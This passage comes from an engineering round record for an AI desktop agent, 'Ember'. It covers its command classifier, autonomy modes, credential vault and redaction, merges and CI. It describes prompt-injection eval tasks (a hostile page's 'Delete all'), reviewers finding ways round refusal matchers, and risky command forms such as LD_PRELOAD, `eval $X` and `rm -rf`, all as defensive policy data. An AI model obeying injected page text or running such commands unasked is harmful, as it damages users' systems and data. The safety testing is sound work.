resolved in 2, all but the P3. At the fix's end 1,186 cases were stricter than before the package, 1,015 of them
package-manager or launcher lines, and 264 distinct lines that ran before ask now, each read by hand: a launcher by its
path, through node or behind a manager (about 110), a secret's path or Ember's own, a publish, a deletion, inline code,
a shell's `-c`, pm2, a terminal or input program, `secret.env`, and the friction listed under Left. The everyday fixture
grew from 490 to 638 lines with none lost but two that moved to asks. Comparison on 596db8e (288,603 cases, five runs
against four baselines): 0 new failures (the 100 recorded), 0 weaker, 0 unproven, 0 outside the mode's limits; looser on
purpose 527 / 527 / 44,557 / 79,938 (Interactive, Assisted with no match, Assisted with a match, Autopilot); stricter
than 681c36a by 7,629; the guard trips as before (45.7% on the classifier probe against 4d64d3a). `npm test` 16,553
passed, 15 skipped, 0 failed; the policy proof was not run.

**Memory** (446846b, f2dbe1d). A Forget, a correction or Forget everything in Settings holds for the conversation it was
made in: nothing much like what went is kept again from a reply, a task's result or the remember tool unless it rests on
the user's own words (f48eaa7, 4ddcd8e, 4e79aef; memory-r9-1, -x9-2, -x9-3). Sign out, an account change and Forget
everything clear the last person's requests, so they don't come back as suggestion chips (97171c1; -r9-2). With memory
turned off by the organisation, or under a lockdown, Settings says so and still offers Forget and Forget everything
(cb74b03; -r9-3). The guard reads what a fact says as well as a secret's name: the re-rate's 41 of 49 secrets kept
became 0, and its review's 40 of 87 became 1 (a recovery phrase with no name the guard knows), with 2 of 152 ordinary
facts refused; over 341,599 lines and string literals and 1,337 whole files `memoryRefusal` answers as on main for every
one and nothing held before is let through (d21ad6f, 786409a, 99ff769; -r9-4, -x9-6, -x9-8). A name or answer length
told in conversation replaces the one from Tell Ember about you (a1cf408; -r9-5), though only where the user tells it of
themself: the first version took a name out of pasted text, the review's P1 (e2a1419, e6148af, 776f0df; -x9-1, -x9-4,
-x9-5). Where speech is unchecked the spoken “get to know me” opens the typed form instead of ending “I'll remember
that” over nothing kept (24b4207; -r9-6); recall says how many facts there are beside the six it gives (d13797d; -r9-7);
the daily question no longer asks who an app, a site, a setting or a place is, or again after “skip” (181c922, 399320d;
-r9-8, -x9-9); and -r9-9, -r9-10 and -r9-12 (307a695).

**Models and extensions** (bec8fde, 53a44ae). A tool that differs from what the user agreed to is taken out before the
session's first request, audited and marked “Changed since you agreed” in Home, and a server that says its list changed
leaves the session at once (a7ab82a, 1e4cbf4, d628488, ad95492, cd81b2d; integrations-r9-1, -x9-1, -x9-4, -y9-1). The
first fix was not enough: a server that answered Ember's own question as agreed and the runtime's with new text still
reached 4 of 4 later requests, and the notices held the conversation 27 s where main took 2.6 s; now no notice asks the
server anything (the same flood takes about 0.1 s), a second notice keeps the server out for the rest of the
conversation, and only tools whose own entry differs are marked. An honest plugin's no-argument tool is no longer marked
at every load (e8a4631; -x9-3). Projects names each file it refuses and why, takes ordinary source and build files, and
refuses password managers' exports and servers' password files again, which the first fix had let through by type
(84f5035, 69b38a5, 17b3a57; -r9-2, -x9-2, a P1, -x9-7). Saved workspaces stay listed when the provider's key or its
address at the same host changes (00e4177, f537d3b; -r9-3, -x9-6); removing or turning off an extension whose store
can't be written says so (bb8910b; -r9-4); and a key pasted with a hidden character is refused, never sent (afd0d14,
1713dc8; -r9-5, -x9-8). integrations-r9-9's fix (1ffce75) was taken back: the runtime puts its path after the address as
typed, query included, so main's check was the consistent one (50224a5; -x9-5).

**The vault** (slice 5, the owner's decision of 2026-11-12: Ember should “ask user once with a vault box where user can
enter information and it can use it without actually reading it”; the slices lane's vault-1 to vault-3, 18 commits from
6aa1945 to 16296e9, then the integration job's merge, review, repair and two checks, into the round at 21f7426). Three
kinds of entry, a login, a card and contact details, each bound to one destination: an app, or a site by its origin as
read from the browser at that moment, never from the page's words or a model. Ember asks once in its own Secure Form, a
window whose title, labels and line saying where the details are for it builds from the kind and the destination (secret
parts in password boxes; the sender and the form's id checked on its three IPC channels; Cancel keeps nothing). The
entries are sealed with `safeStorage`, never when its backend is `basic_text`, in `vault.json` in the data folder (0600;
200 at most; an entry moved by editing the file opens nothing), and Settings › Apps & privacy lists them by kind,
destination and date with Forget and Forget all; Sign out and Forget everything forget them too, and `features.vault:
false`, or a lockdown, turns the vault off. A fill is its own kind of step, `vault_fill`. The policy applies every
“never” first (never-look windows, the system's authentication prompts, Ember's windows, terminals, remote surfaces),
then allows a fill only in Autopilot, announced, in a field of the right role (a password in a password field, a card
number or security code in a secret field, contact details in a field whose own name says so), in the window of the
entry's own app or, for a site, where the address read now is the entry's own (a frame from another site refuses); no
grant, waiver or Assisted check can allow it, and where it may be a step the user said no to it is refused. The model
has one tool, `fill_from_vault`, which names a field and which part of which kind and nothing else. Ember fills it by
the accessibility helpers' own `vault_fill` operation, a method that exists only for this (on Linux, Windows and macOS),
else types it as key events under the borrow's rules, never through the clipboard, and says so when neither works. After
a fill nothing Ember reads, sends, logs or captures holds the value. One redactor (a list kept in memory for the run,
400 values at most; a value is found as filled, escaped, spaced and in the forms in which a site writes a card or a
phone number) stands at every place text leaves for a model, in the one client every session is made by (the conductor,
the workers and the one-shot reviewers), and in the audit log, the logs, screen text quoted whole before it is cut and a
command's output before its lines are cut; a field Ember filled is a secret field for the rest of the task, black in
screenshots, with no picture when that can't be done or a window's title says a value; and after a fill no extension is
called until Ember restarts. The leak test fills every kind of entry with canary values and looks for them in the
model's requests, the runtime's session files, every file in the data folder, the helper's command line and environment
and a screenshot (the leak and worker-safety integration tests: 103 passed, 1 skipped, the real-window journey, which only CI's `el8`
job runs); its first run found that a value with a hyphen made every pattern
invalid and went on unredacted, so a pattern that can't be built now refuses the fill. The first review (vault-3-x9-1 to
-x9-6: 2 P1, 3 P2, 1 P3) found that a secret under six characters (a card's security code) was hidden where it stood, so
the mark's place gave it away (a page listing 000 to 999 would show which was the code) and that the cut of a long
screen text could fall inside a value and pass its first part: such a secret is now never looked for in other text and
its field alone keeps it (`MIN_SECRET` of 6), and screen text is redacted whole before it is cut; the rest made an
extension's failure text a way for a value out (no extension after a fill, blunt on purpose), taught the redactor more
forms (card and phone numbers with up to three characters between digits, an expiry as MM/YYYY, a numeric entity for any
character) and made a 401st watched value refuse the fill. The second (vault-3-y9-1, P2): a command's output was cut
before it was redacted, and is now redacted whole first. The merge (b4e7441, nine conflicted files, all read on three
sides; nothing broke) was checked for the vault against the refusals, Assisted, Autopilot and the seal on 0fa8bf0, the redactor on every
client, commands' cuts, Ember's own windows, first run and the extensions gate; its review, repair and two checks found
no P1: the vault merge's integ-x-1 to -x-6 (2 P2, 4 P3), integ-y-1 to -y-4 (2 P2, 2 P3) and integ-z-1 to -z-4 (1 P2, 3
P3). A command's output over 4 MiB is cut between its first 64 KiB and its tail before the redactor sees it, so a value
on the cut left as a fragment (x-1): the cut now moves off any value (`clearCut`), judged on the text as it will be
read, and a value a colour or control code splits is found too (y-1); the model could type a detail itself into the
field after the user closed the Secure Form (x-2), and a closed form is now the user's no for the task's outcome (x-3);
“What Ember did” showed `vault_fill` (x-4) and Autopilot's card listed fewer kept questions than Ember asks (x-6).
Closing a form that could keep nothing (no keyring, or a Save the keyring, the disk or a full vault refused) was taken
for “You said not now” (y-2): it is answered as unavailable, nobody's no. Save took the first Enter (y-3): it ignores a
repeat and one within the prompt window's arm time. With no keyring the form came up once for every field of a sign-in
(z-2, P2: three forms for three calls): a per-task mark, set when a form answers unavailable (Settled (13)), shows one
and refuses the later fills in that task at once, telling the model in Ember's own fixed words that this computer can't
keep it. `clearCut` held the main thread 1.3 s a side (z-4): it now tries the nearest 64 places a side and then keeps
nothing of that side, 17 ms against 2.7 s; an unfinished escape took a value's first character and the rest went on
(z-1): the decoded text is redacted before the terminal codes are stripped as well as after. Gate on the vault's final
head (a08415d): lint, typecheck and build clean; `npm test` 520 files, 16,414 passed, 17 skipped, 0 failed; the leak and
worker-safety integration tests 103 passed, 1 skipped; the form's journey in a real browser 12 of 12; commands on this
computer 37 passed, 13 skipped; the kill-switch deadline 2 of 2. Policy proof on the merge: pass, 287,678 steps, 0
weaker, 52 stronger (allowed), 24 hard checks; its corpus has no `vault_fill` step, so “no mode but Autopilot fills” is
checked by `vault-fill-policy.test.ts` (3 modes chosen and agreed by 11 policies: a fill is denied in 31 of the 33 and
allowed only in Autopilot with no policy or with only the check off) and not by the proof. Commands comparison on the
repaired merge (a926584, 267,434 cases): 0 failures, weaker asks and unproven, 0 outside the modes' limits.

**The final merge** (the integration job's third run: r9/final off 237fd04, merging the command classes (465bb55), the
vault (a08415d) and this record's first pass (a3341f1)). A usage limit stopped two jobs at about 16:25 UTC on 13
November, this merge after its first two merges (f739499, 21f7426), which were committed with no notes, and
commands-runners. The owner said to carry on with the other models available; both jobs were relaunched and finished on
them, and the first two merges were treated as unverified: each was re-read with `git show --remerge-diff` against the
watch list, and the gate, the policy proof and the commands comparison were run on the tree. Nothing was wrong in
either: the command classes' merge had no conflict and no difference on a re-merge, and the vault was judged against the refusal rules as 681c36a left them; its only conflicts (the
imports of flow.ts and three neighbouring bullets of the rules file) were resolved as the union, every line from one
side. The record's merge (ea276ea) conflicted in one CHANGELOG bullet, written as both sides' sentences. Its review (the
final merge's integ-x-1 to -x-4: 1 P2, 3 P3) found this record contradicting the tree (x-1, this pass); first run's
words promising the AI model never types passwords where the vault now fills them (x-2: “It never lets the AI model type
or see passwords. Only in Autopilot, I can fill in a login, a card or contact details from my vault.”, aa60c19); no
`vault_fill` step in the policy proof's corpus (x-3, left, with the vault's integ-x-5); and a run of Azure Key Vault
secret ids that took 665 to 729 ms to redact where plain text of the same size took 158 (x-4). The fix for the last
(dfbac18) was found by the second review (integ-y-1 to -y-6: 2 P2, 4 P3) to hide less: a value after a note that names
another secrets address went on. The pattern that would hide as much while keeping the bound could not be shown, so by
the integrator's steer it was reverted whole (633b74a): redact.ts is byte for byte what it was before, and x-4 is open
again. Also from that review: at the end of a command run that kept 4 MiB of coloured output the main thread was held
1,360 ms with no vault entry, 1,834 ms with a login, a card and contact details noted and 2,793 ms with three of each
(y-2, P2), against Stop's 300 ms; before the vault the same run held it 1,459 ms, so most of it is the cost of cleaning
itself, older than the vault. The run's end cleaned the same bytes twice; it cleans once now (00dde72, byte for byte
what the model gets, checked on 4 MiB): 966, 1,286 and 1,716 ms. That is still past 300 ms, and is left (below). A Key
Vault secret printed value first, as the REST API does, was not hidden (y-3: 092b2e0); Apps & privacy promised a fill
from the vault where the organisation's policy had turned it off (y-4: 9c0e09c); COMMANDS-WSL-SSH.md named a switch the
window doesn't (y-5: 3a46a97: **Ask me before every command**, and Autopilot asking about a program Ember doesn't know);
and the first-run summary didn't say what the vault keeps (y-6: eaab87f). The check (z) found no P1 or P2: a
differential test of 134,247 generated outputs found nothing that the record merge's redactor hid left unhidden, and
67,787 more hidden now. Two P3s are left. Gate on eaab87f: lint, typecheck and build clean; `npm test` 521 files, 16,725
passed, 20 skipped, 0 failed; the kill-switch deadline 2 of 2; the Home journeys of its panes, first run and the vault
112 of 112 (all 15 journey files, 241 of 241, on the vault's merge); leak and worker-safety 103 passed, 1 skipped;
commands on this computer 37 passed, 13 skipped. Smoke (3 ok), the npm launcher's pack dry run and the sidecar's tests
(148, on this machine's python3, not RHEL 8's 3.6) ran on ea276ea, before the repairs. Commands-runners then merged
without conflict (fa19f89): lint and typecheck clean, `npm test` 16,860 passed, 20 skipped, 0 failed.

**Settled by the integrator, for the owner to overrule.** The owner's decisions left these open; each is written in
place in CLAUDE.md (“2026-11-12” or “2026-11-13, settled by the integrator”), `.claude/rules/agent-and-policy.md` and
§2, and the earlier section's Settled list stands as written there except its (3) and (7), which (1), (2) and (4) here
extend. (1) **A program Ember doesn't know asks in Autopilot**, as a command whose effect Ember can't tell: it may read
secrets or outlive the kill switch, the two things Autopilot keeps. For: neither can be ruled out for a program nobody
has read. Against: the owner's “it should do everything without asking me”, and the closed default makes this common
(against main, 24,878 of the comparison's cases are stricter by `unknown.program` alone and 1,935 by `unknown.verb`).
The user's own words naming the program announce it in every mode. (2) **Assisted never clears a program Ember doesn't
know that the words don't name** (modes-y9-6). For: the reviewer would be judging text whose effect nobody knows.
Against: commands-closed had left the class reviewable, and Assisted asks more. Text nobody can read behind known
programs (`eval $X`, an unread script) still goes to the check. (3) **After a no, only the recognisably same thing is
refused without a question; everything else that may be it asks for the rest of the task, in every mode, never checked
by Assisted and never announced by Autopilot or by the user's earlier words** (2026-11-13). For: three reviews each
found another way round a matcher of “the same thing”, and each wider matcher refused something the user had asked for,
silently. Against: more questions after a no, Autopilot's included: `git push origin feature` after a no to `git push
origin main`, and `rm -rf dist` after a no to `rm -rf build`, ask where they were announced; in Interactive, Delete of
“build” in Files after a no to `rm -rf build` asks where the wider matcher refused it. “Couldn't read” is taken as any
unclear or unknown finding in the refused command, wider than the steer's words; it only adds questions. (4) **Autopilot
keeps one more question, its sixth: a command of the same kind of danger as one the user said no to earlier in the
task** (their no again: it may be that one done another way). Autopilot's card named them only with the vault's bump of
its entry (version 2): “one whose effect it can't tell” covers a program Ember doesn't know, and “one you may have ruled
out” covers the user's own words, asking to be asked first, a deletion sent to the trash and the same kind of danger as
an earlier no. (5) **A step in an app that may be the refused thing is refused in Autopilot**, which has no question to
put for an app step (the takeover rule's precedent). Against: after a no to a command, any app step of its kind (any
deletion in any app after a refused `rm`) is refused until the user's next request; a real question there is new work,
recorded and not built. (6) **The refused kind is bound to the app**, not the window or the site. For: Send in a second
compose window stays refused. Against: in a browser a no to Delete on one site refuses Delete on every site, and a
refused Send in a mail app doesn't refuse a send through webmail in a browser. (7) **A no to a step the user didn't ask
for never silently binds their own request**: their own later step of that kind asks in Interactive and Assisted,
unchecked, and is refused in Autopilot. Against: “not flagged off-task” is weaker than “the user asked for it”. (8) **A
spoken yes on a command card**, **spoken requests and Assisted's check**, **switching modes by voice** and **the
system's authentication prompts never filled** are built as the earlier section's Settled 1, 2, 5 and 4 say; builder E
added that with Voice Match on but not ready nobody's voice chooses a mode that asks less, and that a switch never
agrees to a card.

Judgement calls the lanes made inside these, the owner's to overrule in the same way: a push of HEAD, `@` or a revision
is a push to its remote, so after a no to `git push origin HEAD` a push of another branch there is refused; a word Ember
can't resolve handed to a download-and-run asks in every mode (`npx tool $(date +%F)` asks in Autopilot); an alias, a
hash entry, a trap and a coprocess are held as outliving Stop in Assisted though they last only as long as their shell;
in Autopilot every `service.*` command (stopping one too) and every registry write asks, since the classifier tells
neither start from stop nor a Run key from another; `system.power`, foreground servers, `pkg.system`, `send.ssh`,
`cloud.change` and `system.settings` stay announceable in Autopilot; a risky control's Allow is spent when another
control of the page renames itself or a count in a sentence changes, and only an English list of counts is let through;
the kinds a refused risky step is read by keep three wide links (every security, privacy and system setting and every
step past a warning is one kind; on a page whose title mentions a payment every control is `pay`; a destructive shortcut
is delete, send and close at once); without a keyring Assisted's and Autopilot's agreements last until Ember quits, and
Interactive's own card is still taken from settings.json at start (forging it needs a step that asks below Interactive);
the refused `pkill -n server` family is refused again as at 4d64d3a, in words that are true, where main had come to ask
(commands-held-x9-7); and a project's own script calling a program Ember doesn't know runs as on main.

**Settled by the integrator after the third checkpoint, for the owner to overrule** (continuing the list). (9) **The env
launchers ask as programs Ember doesn't know.** `cross-env`, `cross-env-shell`, `dotenv`, `dotenvx`, `env-cmd` and
`with-contenv` have no row, whatever they are handed, as at 681c36a (the commands merge's integ-y-1, integ-y-2). For: a
launcher loads `./.env`, `.env-cmdrc` and the like with no option at all, which nobody has reviewed, and its assignments
(CC, LD_PRELOAD, NODE_OPTIONS) run code; a row would need every assignment and every file it loads judged in one change,
at the round's last stage. Against: `cross-env NODE_ENV=test jest` asks and its like (52 cases over seven launcher lines
in the proof's first known file), and the user's own words naming the program announce it only as for any program Ember
doesn't know. (10) **Terminal tab and session listings ask**: `it2api list-sessions`, `show-hierarchy` and `show-focus`,
and `zellij action query-tab-names`, `list-clients` and `dump-layout` lost the rows the commands lane gave them
(`unknown.verb`: Autopilot asks, Assisted never checks, the user's own words naming them announce). For: they print
session and tab names the user may not mean to share, and the lane's card line for a secret (“Reads what your own
terminal shows”) would be untrue of a list of names. Against: they only list; `zellij ls`, `zellij list-sessions` and
`zellij --version`, `kitten @ get-colors`, `nvr --serverlist` and `it2api --help` run, and tmux's listings
(`list-windows`, `list-panes -F`, `display-message -p`) have run since before the round. (11) **“Ask me first” holds the
step the user's words name, and no other**: with `rm -rf build` and “delete the build folder, but ask me first”,
Autopilot asks; with “tidy up, but ask me first” it announces, as an off-task step. Against: “ask me first” anywhere in
a task could hold every command. “Don't ask me first” and “you don't need to ask me first” beside a deletion also make
Autopilot ask (the commands merge's integ-y-3, left: only ever stricter). (12) **A redaction speed-up was reverted
because it hid less** (633b74a, above): the run of Azure Key Vault ids stays slow on adversarial output (0.7 s for 1.4
MB, as before the round's vault) rather than hide a value the old pattern hid. Against: the stop is open again (the
stop-yield package and round ten's r10-commands then closed it for all but output that holds ids and a `"value"`,
below). (13) **A per-task mark, “the vault can't keep anything here”**: a Secure Form that could keep nothing (no
keyring, or a Save the keyring, the disk or a full vault refused) is shown once in a task and answered as nobody's no,
and later fills in that task are refused with no form, the model told in Ember's own fixed words (the vault merge's
integ-y-2, integ-z-2). For: one form per field of a sign-in is three forms for three calls, and closing a form that
could keep nothing isn't a no. Against: any unavailable sets it, a Save the disk refused once included, so a passing
failure means no more forms in that task, and a Cancel after a refused Save is nobody's no though the person may have
meant one. (14) **The vault's open calls, from its lane**, each the owner's: a secret under six characters (a card's
security code) is kept by its field alone, so a page that repeats the code outside its field isn't hidden (the other
road, not to keep or fill short secrets, was not taken); no extension is called after a fill until Ember restarts (the
narrower fix, ending the conversation from the failure hook when the error holds a value, depends on what the runtime
does with an abort there, which couldn't be checked); and the bubble and Home, which a person reads, are not redacted.

**What CI found, and how each was settled.** The eval's two injection tasks and safety.test.ts in the `el8` job failed
from the third checkpoint: after a “Not now” to the hostile page's “Delete all”, the user's own “Add comment” was
refused without a question, because 445b38b counted a risky step of no known kind as every kind. The eval-fix lane's fix
(2f0d8d2) gave such a step no kind; its review found that fix a loosening in Assisted and Autopilot (a refused “Delete
history”, then “Clear history” done: evalfix-x9-2, P1) and an older fault since 445b38b (a no to a page's step refusing
the user's own: -x9-1, P1), so it was never pushed alone and its findings were repaired inside modes-y9; both jobs were
green at 3d9b4f2. project-live's first-run journey still expected memory off after the agreement: the test was stale,
the product right, and it now walks all five rows from a profile with no settings.json (8457532, f6a7edd; cifix-1). The
Windows job's hit test found another window over the Ask field once; the cause was not established (Ember's own hello
bubble was the candidate), so the test waits, names the window, and fails if one of Ember's own windows covers the field
for 2 s (4e110b2, 5a5ab72; cifix-2, cifix-x9-1); the job passed for a while and then failed at 16f5ee2 and again at
d41898c, and it was not the hello bubble: Ember's own read of the app the box opened over was handing that app the
foreground, which closed the box (named and fixed after the round's push, below). The `el8` voice step failed on two
pushes, on different tests. At 03ebf5c it failed on the room-talk wake, having passed on the six other pushes with the
same voice code; voice-roomtalk reproduced and fixed it (above). At a3cf645 it failed on the C API run, in a test this
round added (8a52cd0: “never takes a refusal said as Ember stops reading its question for a yes, and hears an answer
said just after it whole”): “Yes, please.” said 0.3 s after Ember stopped was judged unclear and nothing was sent, in
one rendition of a synthesised voice, while the WebAssembly run passed (43, 1 skipped). Package voice-answer-take
measured it: 40 renditions of each of the three answers, replayed as the test replays them (Ember's read-out until 0.1 s
after “stopped”, the answer 0.3 s after it, in the room's noise), on both backends and on 681c36a. 3 of 120 came out as
other words (“Yes, we.”, “Guess please.”, “Well, thanks.”), the same three on the C API and on WebAssembly and on
681c36a, so a3cf645 changed nothing for any rendition. The product heard each take whole: the spotter fired on none (the
room-talk rule never applied), no take was judged cut by Ember's voice, and handed straight to the recogniser with 0 to
500 ms of the room before them 1 to 2 of 40 for each phrase came out wrong at any lead, so no lead is better. It is the
synthesised voice's rendition, 1 to 2 of 40 for a phrase, under the brief's one in ten for a product finding; the
product then asks again and allows nothing, which is right. The test had asked for more than the product promises (one
chance rendition of each of three answers: it would fail about one run in fourteen), so it now tries up to four
renditions, the first that leaves must leave as the right answer in the answer window, none may leave as anything else
or be taken for begun under Ember's voice, and one must be heard; nothing in app/ changed (2efb088; the review's one
finding, P3, was a body line past 90 columns). It passed 44 of 44 on the C API and 43 of 43 with one skipped on
WebAssembly, twice each. The macOS job failed once on an accessibility key collision in a test's 200-row window: the
test now holds what the keys promise (product-platform-flaky-3), and the product finding behind it is left (below). The
checks job failed once in the device-code step on GitHub's own 400 `request_failed`: the step retries passing trouble
and still fails at once on a refused client id (093eaf2; product-platform-flaky-4). At 3d9b4f2 every job passed: 18,
with 4 skipped by design (publishing, macOS on Intel, SSH to Linux arm64, commands and SSH on macOS); no job failed at
0fa8bf0 or 681c36a; at a3cf645 `el8` failed in the voice step, as above. At 237fd04 (voice-answer-take merged) the `el8`
job was cancelled at its own 25-minute limit, 17 seconds into the second footprint run, with every test before it
passing: the speech step had grown from 10 min 15 s at 0fa8bf0 to 17 min 4 s (the room-talk test alone takes 190 s on
WebAssembly and 90 s on the C API, the answer-window tests about 60 s each), so the job's limit is now 40 minutes, with
no test skipped or shortened (c3eefc7). CI's result for the final head, 16f5ee2, was not known when this was written; it
is under “After the round's push” below. The `ssh-macos` job of remote.yml, which pull requests don't run, has not been
dispatched for install-docs-r9-1's fix. The macOS job was cancelled too at 237fd04, after 15 minutes with no runner
assigned (cause unknown, not re-run).

**The safety harnesses at the fifth checkpoint (681c36a).** Policy proof against main (01493d0): pass. Below Interactive
287,678 steps, 0 weaker and 52 stronger, all Enter or a click on a bare “Open” in a dialog that warns of harm, which
asks every time now (safety-privacy-r9-2) and is recorded as intended (`allow/intended-round9.json`); with those
allowed, Interactive decides as main's Work without asking with every scope on; Assisted with a check that never matches
decides exactly as Interactive; 24 hard checks pass. Commands comparison, 267,691 cases through the classifier and the
run_command flow: at the defaults 0 failures, 0 weaker asks and 0 unproven against 4d64d3a, 848a566 and 01493d0, the
4,233 commands looser than 4d64d3a all of the allowed kinds; with Assisted's check matching, 42,904 commands are looser
on purpose (asked, now announced) and 0 are outside the mode's limits; in Autopilot 77,141 and 0. In each run only the
comparison's plausibility guard trips: 49.1 % of what the baseline ran still runs, under its 50 % line. That is the
closed default, a sweeping tightening on purpose: at commands-closed's resolve, 73.1 % of what stopped running against
4d64d3a stopped for `unknown.program` or `unknown.verb` alone, and leaving those out reads 85.9 %. The guard was adapted
on that evidence in a copy of the harness and verified adversarially (whether a probe that hears nothing could now
pass), not lowered: sound in its logic at the second verification (no P1; every mutant still fails), but its fork had
gone stale when the modes' repair widened `RUNS_LATER` in the original (G2-1) and a probe deaf on one platform could
pass inside its margin (G2-2, P2: it needs a per-platform line, or a positive control: the candidate's own everyday
lines must run on both probes in every platform context). It was not used for the final runs, which therefore read as
before. a3cf645 adds only app/voice/engine.ts and its tests to 681c36a, which neither harness reads; the final tree's
numbers are in the paragraph after the gate's.

**Gate, and what could not run here.** On the merged tree at a3cf645: lint, typecheck and build pass; `npm test` 16,373
passed, 15 skipped, 0 failed; the voice suite on the voice lane's head 43 passed and 1 skipped on WebAssembly, 44 passed
on the C API. On earlier merged trees the full unit run had one to three time-sensitive failures while the harnesses ran
beside it (memory.test.ts's recall time budget, commands-redact's linear-time test, sidecar-host-e2e,
perception-sidecar's restart count), each passing alone. The build machine has no pyatspi or gi, so the Linux desktop
suites (AT-SPI, X11, desk, safety) did not run on it, and no gsettings schemas, so nor did the eval's settings tasks;
CI's `el8` and `eval` jobs run both, and its Windows and macOS jobs the native suites. Not run anywhere yet:
remote.yml's `ssh-macos` job, which pull requests don't run (install-docs-r9-1's fix for zsh's card rests on it); `npm
run eval:review` on the conversation's model; a real microphone and speakers, a real Windows loopback for the output
watch, and a screen reader.

**The safety harnesses on the final tree.** Policy proof against main (01493d0): pass on 21f7426, and again on eaab87f
by the final merge's check, 146 s: 287,678 steps, 0 weaker and 52 stronger (the same 52, allowed), flags lost 0, 24 hard
checks; none of the merges since touches the policy or the worker's action path. Commands comparison (against 681c36a,
4d64d3a, 848a566 and main, the default and the four modes), at the final merge's head eaab87f: 284,012 cases; 0 new
failures (100 against 681c36a, all recorded, none worse), 0 weaker asks, 0 unproven, 0 outside the mode's stated limits
(the modes' list of what outlives Stop now holds the command classes' rules) and 0 tighter than the defaults; looser on
purpose 79,461 in Autopilot, 44,363 in Assisted with a match (the check was consulted 43,836 times), 527 in Assisted
with none and 527 in Interactive; 4,121 looser than 4d64d3a, all of the allowed kinds, and none than 848a566 or main.
Only the guard trips, as at ea276ea, aa60c19 and eaab87f (the checks that measured it) (46.3% of what 4d64d3a ran on the classifier probe, 44.3% on the flow
probe; 49.3% and 47.9% against 848a566). Commands-runners was measured on its own tree (596db8e, above). The merged head
fa19f89 then had the whole gate and both harnesses on a frozen copy, one command at a time: lint and typecheck clean;
`npm test` 521 files passed and 2 skipped, 16,860 tests passed, 20 skipped, 0 failed; the kill-switch deadline test 2 of
2; the launcher's pack dry run; the sidecar's tests (148, on this machine's python3, not 3.6); the integration suite
with the speech models, 17 files and 218 tests passed, 567 skipped; the voice suite on WebAssembly 43 passed and 1
skipped, and on the C API 44 passed; the build; the renderer journeys, 15 files and 241 tests; the character lab; smoke,
3; the vault's leak and the worker's safety suites, 103 passed and 1 skipped. The policy proof passed there too with
the same figures (287,678 steps, 0 weaker, 52 stronger and allowed, flags lost 0, 24 hard checks), on a corpus gathered
before this round's tests and PLAN names (its `--check` says so). The commands comparison there ran 288,957 cases in
the default and the four modes: 0 new failures (100 against 681c36a, all recorded), 0 weaker asks, 0 unproven, 0
outside the mode's stated limits, 0 tighter than the defaults; looser on purpose 79,948 in Autopilot, 44,570 in
Assisted with a match, 527 in Assisted with none and 527 in Interactive; 4,121 looser than 4d64d3a, all allowed, none
than 848a566 or main; every run ends on the guard alone (45.7% against 4d64d3a). The commits after fa19f89 change only
ci.yml's time limit and these documents.

**Consent and departures.** `CONSENT_VERSION` went from 8 to 9 with slice 4 (the agreement now turns on what is left
switched on; 8 came with spoken answers before the round). `FEATURE_CONSENT_VERSION`: `autonomy` 2 to 3 (Interactive's
card, which replaced Work without asking's), new entries `assisted` (2 after -x9p-4) and `autopilot` (1, then 2 with the
vault: its card says Autopilot fills from the vault, and names “one you may have ruled out”). The vault took
`CONSENT_VERSION` from 9 to 10: “Before Ember starts” says what the vault keeps and that only Autopilot uses it, and,
from the final merge, that the AI model never types or sees passwords; the first-run summary says both in Ember's own
voice, with its lock line (“If you give me a login, a card or contact details in my Secure Form, I keep them in my
vault, locked with your computer's keyring.”), each paired with the full text's sentence; `CONSENT_CHANGES[10]` tells a
returning user. Neither is released (main has 8), so the final merge's two copy changes needed no bump. Interactive's
card still says “It never types passwords and never acts in sign-in prompts”, true of Interactive, which never fills;
changing it would bump `autonomy` for a true sentence. The voice lane bumped nothing: on Linux with parec the recogniser
now also reads up to 3 s of what the speakers' stream played, on this computer, to tell the speakers from the user; the
“Hey Ember” card, which first run's listening row shows in full, already says Ember listens to what the speakers play
for that (“Before Ember starts” itself doesn't), and nothing of it is kept, logged or sent; if the owner reads “listens”
more narrowly it is a bump. Memory's note was not bumped for the `<memory_changed>` note, which carries ids the
conversation already has and no fact. §2 changes with this record: “Approvals”, “Commands” and §5's Confirm row and
commands paragraph now say what the round built (Assisted's never-cleared list, Autopilot's kept questions, the rule for
a no, the closed default, `approvals.maxMode`, the yes asked by the voice's rise, the vault, the refusal of typing into
the user's terminals), and §1's commands paragraph says commands on this computer are on from first run. Recorded
because they change what a rule says: steps in the system's Settings and security apps no longer all ask in Interactive
(a switch or a choice there, and a first step there the user didn't ask for, do); the classifier's default is closed;
commands-held holds corrected option tables to 4d64d3a's reading, so some lines the manual reads as safe ask or are
refused; the eval's safety gate is measured in Interactive; and the mode can't be raised through settings.json.

**Left.** Round ten's scores (the eleven challengers' and the companion's re-rater's, which this round deferred) are in
its entry below, and so is CI's result for the final head, 16f5ee2 (“After the round's push”). The re-rate's commands
P1s are fixed as classes (commands-remote-r9-1 to -r9-7); -r9-9 to -r9-11 (P2) in part (the lists below); the vault
answers every -r9-K3 gap but the ones its own left list names. Not rated this round, and rated in round ten: the
companion and Ask, and every area but integrations by a challenger. Not taken up in this round (round ten's
r10-integrations took them up, below): the challenger's integrations-c9-1 to -c9-5 (P2: the review card shows less than
the model reads of a tool; “every use is in What Ember did” while it draws none; a question shows the first 200
characters of a call's arguments; the runtime follows a remote server's redirect to a host no card named; a plugin whose
program isn't installed is “Added” and never says why) and -c9-6, -c9-7 (P3); commands-remote-r9-12 to -r9-16 (P3);
voice-listening-r9-14, -r9-16 and -r9-17 (P3).

Modes: modes-y9-y9-8, partly (P2: a recipient or a selected file named only in a list or table, and a bare number in a
cell, don't spend a risky yes) and modes-y9-y9-10 (P3: `ssh-agent` and `ControlPersist` outlive Stop); the holding words
and the let-through counts are English only; HEAD is not resolved to its branch; ids a template builds from a new
program's name are reviewable in Assisted until judged; the card's held-back line was not looked at in a real render;
fill_cells has no “may be” tier; the item selected in a file manager is not among a refused step's words;
`showsEmberData` reads titles only (“settings.json - Notepad” isn't caught; the mode itself is behind the seal); the
extensions gate's expiry reads as a no, and a command stopped while running is not kept as refused; the double
announcement in an app the user didn't ask about; the check for WSL apps' steps; no standing mark on the bubble while a
task works in Autopilot; “replace” into an empty rich-text box; a command's card still says “Ember's review:” where Home
says check, and a question doesn't say that the check found no match (the audit does). From the eval-fix lane: L2 (P2: a
shortcut whose effect Ember can't tell has no kind), L4 and L5 (P3) and evalfix-x9-4 (P3: the worker-level test doesn't
pin safety.test.ts's three questions); its L1 was closed inside modes-y9 as evalfix-x9-3 (above). Slice 4: slice4-y9-2
(P3: two headings of “Before Ember starts” lead with the old default), -x9-5's rest (P3: the returning user's wording of
